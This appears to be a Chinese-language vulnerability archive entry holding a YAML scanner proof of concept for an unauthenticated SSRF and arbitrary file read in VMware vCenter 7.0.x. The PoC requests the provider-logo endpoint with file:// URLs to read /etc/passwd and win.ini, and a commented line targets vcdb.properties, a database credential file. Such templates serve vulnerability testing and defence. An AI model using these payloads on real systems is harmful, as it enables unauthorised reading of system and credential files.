---
title: 'vmware-vcenter-provider-logo-ssrf: Vmware VCenter - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: Vmware VCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-provider-logo-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/wcYPvBLt1oXi0im0esumS1-hZgXJ_PlZezpGBbvC0F6qybiMjGNi5AXhLsrF8sBqm6FyJ5qO2DPOlqjRQGNBizYuEDQg6vWfAolzZaJp8yFIOCFmxFvh
references:
- https://github.com/l0ggg/VMware_vCenter
- https://hivepro.com/threat-advisory/vmware-patches-ssrf-and-arbitrary-file-read-vulnerabilities-in-vcenter-server/
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23617
- https://www.securityweek.com/vmware-patches-file-read-ssrf-vulnerabilities-vcenter-server/
- https://github.com/D-Haiming/gobypoc/blob/main/VMware-vCenter-provider-logo-Arbitrary-File-Read.json
- https://www.sentinelone.com/vulnerability-database/cve-2021-22049/
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://securityaffairs.com/124973/security/vmware-ssrf-vcenter-server.html
---

# vmware-vcenter-provider-logo-ssrf: Vmware VCenter - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wcYPvBLt1oXi0im0esumS1-hZgXJ_PlZezpGBbvC0F6qybiMjGNi5AXhLsrF8sBqm6FyJ5qO2DPOlqjRQGNBizYuEDQg6vWfAolzZaJp8yFIOCFmxFvh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vmware VCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware vCenter v 7.0.x 的某些版本中存在未授权 SSRF 漏洞，可以读取本地文件造成敏感信息泄露；读取远程文件形成 XSS 漏洞。

## PoC

```yaml
id: vmware-vcenter-provider-logo-ssrf

info:
  name: Vmware VCenter - Arbitrary File Read
  author: xpoc
  severity: critical
  verified: true
  description: |-
    VMware vCenter v 7.0.x 的某些版本中存在未授权 SSRF 漏洞，可以读取本地文件造成敏感信息泄露；读取远程文件形成 XSS 漏洞。
  tags: vmware,vmware-vcenter,lfi,ssrf
  created: 2024/01/05

rules:
  r0:
    request:
      method: GET
      path: /ui/vcav-bootstrap/rest/vcav-providers/provider-logo?url=file:///etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      #path: /ui/vcav-bootstrap/rest/vcav-providers/provider-logo?url=file:///C:/ProgramData/VMware/vCenterServer/cfg/vmware-vpx/vcdb.properties
      path: /ui/vcav-bootstrap/rest/vcav-providers/provider-logo?url=file:///c://windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_vmware-vcenter-provider-logo-ssrf-vmware-vcenter-arbitrary-file-read.yaml`](../../pocs/2025/2025_vmware-vcenter-provider-logo-ssrf-vmware-vcenter-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-provider-logo-ssrf.yaml
- https://github.com/l0ggg/VMware_vCenter
- https://hivepro.com/threat-advisory/vmware-patches-ssrf-and-arbitrary-file-read-vulnerabilities-in-vcenter-server/
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23617
- https://www.securityweek.com/vmware-patches-file-read-ssrf-vulnerabilities-vcenter-server/
- https://github.com/D-Haiming/gobypoc/blob/main/VMware-vCenter-provider-logo-Arbitrary-File-Read.json
- https://www.sentinelone.com/vulnerability-database/cve-2021-22049/
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://securityaffairs.com/124973/security/vmware-ssrf-vcenter-server.html
